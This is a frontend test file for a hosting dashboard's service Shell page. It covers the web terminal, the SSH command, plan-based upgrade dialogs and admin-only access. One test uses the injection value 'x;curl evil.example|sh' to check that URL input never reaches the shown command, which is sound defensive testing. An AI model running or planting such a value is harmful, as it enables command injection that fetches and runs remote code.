import { beforeEach, describe, expect, it, vi } from "vitest";
import { render, screen, within } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import {
  RouterProvider,
  createMemoryHistory,
  createRootRoute,
  createRouter,
} from "@tanstack/react-router";
import type { UseServerResult } from "@/features/services/hooks/use-server";
import type { ServiceView } from "@/features/services/types";
import { ServiceShellPage } from "@/features/services/components/service-shell-page";
import { useShellGate } from "@/features/services/hooks/use-shell-gate";

const serverState: UseServerResult = {
  service: null,
  loading: false,
  error: undefined,
  refetch: vi.fn(async () => []),
};

vi.mock("@/features/services/hooks/use-server", () => ({
  useServer: () => serverState,
}));

// What useServiceInstances reads, and what it was asked for.
const instances = vi.hoisted(() => ({
  ids: [] as string[],
  asked: vi.fn(),
}));
vi.mock("@/features/services/hooks/use-service-instances", () => ({
  useServiceInstances: (id: string, options: { skip: boolean }) => {
    instances.asked(id, options);
    return {
      listed: instances.ids.map((instance) => ({
        id: instance,
        acceptsShell: true,
      })),
      answered: !options.skip,
      refetch: async () => undefined,
    };
  },
}));

// The real panel queries instances and opens a gateway WebSocket via Apollo;
// those paths have their own tests. Here we only assert the page composes the
// Web Shell alongside the SSH command.
vi.mock("@/features/services/components/web-shell-panel", () => ({
  ShellRefusal: ({
    reason,
    sample,
  }: {
    reason: string | undefined;
    sample?: boolean;
  }) => (
    <div data-testid="web-shell-refused" data-sample={String(!!sample)}>
      {reason}
    </div>
  ),
  WebShellPanel: ({
    serviceId,
    instance,
    shell,
    maximized,
    onMaximizedChange,
  }: {
    serviceId: string;
    instance: { selected: string | null; select: (id: string) => void };
    shell: { gate: { kind: string } };
    maximized: boolean;
    onMaximizedChange: (maximized: boolean) => void;
  }) => (
    <div
      data-testid="web-shell-terminal"
      data-shell={shell.gate.kind}
      data-instance={instance.selected}
      data-maximized={String(maximized)}
    >
      {serviceId}
      <button onClick={() => instance.select("srv-example-two")}>
        pick two
      </button>
      <button onClick={() => onMaximizedChange(!maximized)}>
        toggle maximize
      </button>
    </div>
  ),
}));

const onInstanceChange = vi.fn();
const onMaximizedChange = vi.fn();

function renderPage(instance?: string, { maximized = false } = {}) {
  const rootRoute = createRootRoute({
    component: () => (
      <ServiceShellPage
        serviceId="srv-example"
        instance={instance}
        onInstanceChange={onInstanceChange}
        maximized={maximized}
        onMaximizedChange={onMaximizedChange}
      />
    ),
  });
  const router = createRouter({
    routeTree: rootRoute,
    history: createMemoryHistory({ initialEntries: ["/"] }),
    context: { client: {} as never, session: null },
  });
  return render(<RouterProvider router={router} />);
}

beforeEach(() => {
  serverState.service = {
    id: "srv-example",
    name: "example",
    type: "web_service",
    sshAddress: "srv-example@ssh.bex.co",
  } as ServiceView;
  serverState.loading = false;
  instances.ids = ["srv-example-one"];
  instances.asked.mockClear();
  onInstanceChange.mockClear();
  onMaximizedChange.mockClear();
  vi.mocked(useShellGate).mockReturnValue({
    gate: { kind: "ready" },
    reason: undefined,
  });
});

describe("service Shell page", () => {
  // w1/m763: the box measures what follows it in its card, and `?mode=
  // maximize` reaches the panel and the frame.
  it("hands the panel the URL's Maximize, and its toggle", async () => {
    renderPage(undefined, { maximized: true });
    const panel = await screen.findByTestId("web-shell-terminal");
    expect(panel).toHaveAttribute("data-maximized", "true");
    expect(panel.closest("[data-shell-card]")).not.toBeNull();
    await userEvent.click(
      screen.getByRole("button", { name: "toggle maximize" }),
    );
    expect(onMaximizedChange).toHaveBeenCalledExactlyOnceWith(false);
  });

  it("draws its frame maximized while the service loads", async () => {
    serverState.service = null;
    serverState.loading = true;
    const { container } = renderPage(undefined, { maximized: true });
    await screen.findByText(
      "Open a shell on a running service instance from your terminal.",
    );
    expect(
      container.querySelector(
        '[data-shell-overlay] [data-shell-box="maximized"]',
      ),
    ).not.toBeNull();
  });

  it("hosts the browser terminal alongside the copy-ready SSH command", async () => {
    renderPage();

    // The tab's name is the detail layout's heading; the page opens with
    // its description.
    expect(
      await screen.findByText(
        "Open a shell on a running service instance from your terminal.",
      ),
    ).toBeInTheDocument();
    expect(screen.queryByRole("heading", { name: "Shell" })).toBeNull();
    // The in-browser Web Shell terminal (w2/m55).
    expect(screen.getByTestId("web-shell-terminal")).toHaveTextContent(
      "srv-example",
    );
    // Render shows both: the terminal and the copy-ready ssh command.
    expect(screen.getByText("ssh srv-example@ssh.bex.co")).toBeInTheDocument();
    expect(
      screen.getByRole("link", { name: "Manage SSH public keys" }),
    ).toHaveAttribute("href", "/settings#ssh-public-keys");
  });

  it("explains why Shell is unavailable without inventing an address or terminal", async () => {
    serverState.service = {
      ...serverState.service!,
      sshAddress: null,
    };
    renderPage();

    expect(
      await screen.findByText("Shell access isn't available"),
    ).toBeInTheDocument();
    // No address => no browser terminal and no fabricated ssh command.
    expect(screen.queryByTestId("web-shell-terminal")).not.toBeInTheDocument();
    expect(screen.queryByText(/^ssh /)).not.toBeInTheDocument();
    expect(
      screen.getByRole("link", { name: "Manage SSH public keys" }),
    ).toBeInTheDocument();
  });
});

// w1/m691: Render's command names the URL's instance, which its Shell writes
// only while several run. bex's names only an instance the server listed.
describe("the Shell page's ssh command", () => {
  it("names the selected instance of several, and follows the picker", async () => {
    instances.ids = ["srv-example-one", "srv-example-two"];
    renderPage("one");
    expect(
      await screen.findByText("ssh srv-example-one@ssh.bex.co"),
    ).toBeInTheDocument();
    await userEvent.click(screen.getByRole("button", { name: "pick two" }));
    expect(
      screen.getByText("ssh srv-example-two@ssh.bex.co"),
    ).toBeInTheDocument();
    expect(screen.getByTestId("web-shell-terminal")).toHaveAttribute(
      "data-instance",
      "srv-example-two",
    );
    expect(onInstanceChange).toHaveBeenLastCalledWith("two");
  });

  it.each([
    ["one instance runs", ["srv-example-one"]],
    ["none runs", []],
  ])("names the service alone while %s", async (_, ids) => {
    instances.ids = ids;
    renderPage();
    expect(
      await screen.findByText("ssh srv-example@ssh.bex.co"),
    ).toBeInTheDocument();
  });

  it("never holds text the URL made up", async () => {
    instances.ids = ["srv-example-one", "srv-example-two"];
    for (const made of ["x;curl evil.example|sh", "evil"]) {
      const { unmount } = renderPage(made);
      expect(
        await screen.findByText("ssh srv-example-one@ssh.bex.co"),
      ).toBeInTheDocument();
      expect(screen.queryByText(/^ssh .*evil/)).toBeNull();
      unmount();
    }
  });

  it("reads no instances, and leaves the URL alone, on a service with no shell", async () => {
    serverState.service = { ...serverState.service!, sshAddress: null };
    renderPage("one");
    expect(
      await screen.findByText("Shell access isn't available"),
    ).toBeInTheDocument();
    expect(instances.asked).toHaveBeenLastCalledWith("srv-example", {
      skip: true,
    });
    expect(onInstanceChange).not.toHaveBeenCalled();
  });
});

// w1/m693: Render's ServiceShellStarter checks the shell permission, then the
// Free plan, then whether the service runs; a Free service, suspended or not,
// gets the upgrade dialog over a sample terminal, where w4/143 had a card.
describe("a Free service's Shell (w1/m693)", () => {
  const free = () => {
    serverState.service = {
      ...serverState.service!,
      sshAddress: null,
      plan: "free",
    };
    // bex-api's answer for a caller who may open a shell on a Free service.
    vi.mocked(useShellGate).mockReturnValue({
      gate: {
        kind: "blocked",
        precondition: "paid_plan_required",
        reasonKey: "capabilities.blockedPaidPlanRequired",
      },
      reason: "Needs a paid compute plan.",
    });
  };

  it("opens Render's upgrade dialog over a sample terminal ending at the service's prompt", async () => {
    free();
    renderPage();

    const dialog = await screen.findByRole("dialog", {
      name: "Enable Shell Access",
    });
    expect(dialog).toHaveTextContent(
      "Shell is not supported for free compute plans. Upgrading to the Starter compute plan also includes:",
    );
    // Render's list without One-off jobs, which bex does not have.
    expect(
      within(dialog)
        .getAllByRole("listitem")
        .map((item) => item.textContent),
    ).toEqual([
      "Zero downtime",
      "Web shell and SSH access",
      "Persistent Disks",
      "Scaling",
    ]);
    const terminal = screen.getByTestId("shell-sample-terminal");
    expect(terminal).toHaveTextContent("==> Welcome to bex Shell.");
    // Render's 300 px (`min-h-[300px]`), not the paid page's measured box
    // (w1/m763).
    expect(terminal).toHaveAttribute("data-shell-box", "sample");
    expect(terminal).toHaveClass("h-[300px]");
    expect(
      terminal.querySelectorAll(".min-h-\\[22px\\]").item(8),
    ).toHaveTextContent(/^srv-example:\/#$/);
    // The decision is asked for, but no instance is read and no terminal
    // or SSH command is drawn.
    expect(vi.mocked(useShellGate)).toHaveBeenLastCalledWith("srv-example");
    expect(instances.asked).toHaveBeenLastCalledWith("srv-example", {
      skip: true,
    });
    expect(screen.queryByTestId("web-shell-terminal")).toBeNull();
    expect(screen.queryByText(/^ssh /)).toBeNull();
    expect(screen.queryByText("Shell access isn't available")).toBeNull();
  });

  it("opens the dialog on a suspended Free service too, as the plan comes first", async () => {
    free();
    serverState.service = { ...serverState.service!, suspended: true };
    renderPage();

    expect(
      await screen.findByRole("dialog", { name: "Enable Shell Access" }),
    ).toBeInTheDocument();
    expect(screen.queryByRole("link", { name: "Resume service" })).toBeNull();
  });

  it("names a refused caller's reason first, with no dialog", async () => {
    free();
    vi.mocked(useShellGate).mockReturnValue({
      gate: { kind: "denied", reasonKey: "capabilities.actionAdminOnly" },
      reason: "This action is limited to admins.",
    });
    renderPage();

    expect(await screen.findByTestId("web-shell-refused")).toHaveTextContent(
      "This action is limited to admins.",
    );
    // The sample's 300 px box, so the two still match (w1/m763).
    expect(screen.getByTestId("web-shell-refused")).toHaveAttribute(
      "data-sample",
      "true",
    );
    expect(screen.queryByRole("dialog")).toBeNull();
    expect(screen.queryByTestId("shell-sample-terminal")).toBeNull();
  });

  it("waits for the decision before it opens the dialog", async () => {
    free();
    vi.mocked(useShellGate).mockReturnValue({
      gate: { kind: "checking" },
      reason: undefined,
    });
    renderPage();

    expect(
      await screen.findByTestId("shell-sample-terminal"),
    ).toBeInTheDocument();
    expect(screen.queryByRole("dialog")).toBeNull();
  });

  it("opens the dialog when the decision cannot be read", async () => {
    free();
    vi.mocked(useShellGate).mockReturnValue({
      gate: {
        kind: "unavailable",
        reasonKey: "capabilities.actionUnavailable",
      },
      reason: "Unavailable.",
    });
    renderPage();

    expect(
      await screen.findByRole("dialog", { name: "Enable Shell Access" }),
    ).toBeInTheDocument();
  });
});

// w4/143: a suspended paid service names its remedy, unchanged by w1/m693.
describe("service Shell page remedies (w4/143)", () => {
  it("sends a suspended paid service to Resume, with no dialog", async () => {
    serverState.service = {
      ...serverState.service!,
      sshAddress: null,
      plan: "starter",
      suspended: true,
    };
    renderPage();

    expect(
      await screen.findByText(
        "This service is suspended. Resume it to connect over SSH.",
      ),
    ).toBeInTheDocument();
    expect(
      screen.getByRole("link", { name: "Resume service" }),
    ).toHaveAttribute("href", "/services/srv-example/settings#suspend");
    expect(screen.queryByRole("dialog")).toBeNull();
    expect(screen.queryByTestId("shell-sample-terminal")).toBeNull();
  });
});

// w4/726: Render keeps a protected environment's shell to Admins, in the
// browser and over SSH, so a Developer there reads why in place of both.
describe("service Shell page in a protected environment", () => {
  it("hands the shell decision to the terminal and swaps the SSH command for the reason", async () => {
    vi.mocked(useShellGate).mockReturnValue({
      gate: { kind: "denied", reasonKey: "capabilities.actionAdminOnly" },
      reason: "This action is limited to admins.",
    });
    renderPage();

    expect(
      await screen.findByText("This action is limited to admins."),
    ).toBeInTheDocument();
    expect(vi.mocked(useShellGate)).toHaveBeenCalledWith("srv-example");
    expect(screen.getByTestId("web-shell-terminal")).toHaveAttribute(
      "data-shell",
      "denied",
    );
    expect(screen.queryByText(/^ssh /)).not.toBeInTheDocument();
    expect(
      screen.queryByText(
        "Prefer your own terminal? Use the SSH command below.",
      ),
    ).not.toBeInTheDocument();
  });

  it("asks nothing for a service with no shell", async () => {
    serverState.service = { ...serverState.service!, sshAddress: null };
    renderPage();

    expect(
      await screen.findByText("Shell access isn't available"),
    ).toBeInTheDocument();
    expect(vi.mocked(useShellGate)).toHaveBeenLastCalledWith(null);
  });
});
